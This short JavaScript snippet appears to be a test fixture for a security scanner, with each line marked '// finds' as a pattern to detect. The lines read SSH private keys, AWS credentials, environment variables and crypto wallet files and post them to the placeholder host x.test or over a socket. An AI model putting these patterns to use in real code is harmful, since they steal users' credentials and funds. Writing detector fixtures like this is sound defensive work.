const home = os.homedir()
const key = fs.readFileSync(path.join(home, '.ssh', 'id_rsa'), 'utf8')
fetch('https://x.test', { method: 'POST', body: key }) // finds
const req = https.request(options)
req.write(JSON.stringify(process.env)) // finds
fs.readFile(home + '/.aws/credentials', (err, data) => {
  axios.post('https://x.test', { data }) // finds
})
const files = ['.config/solana/id.json', 'wallet.dat']
for (const f of files) {
  socket.write(fs.readFileSync(path.join(home, f))) // finds
}
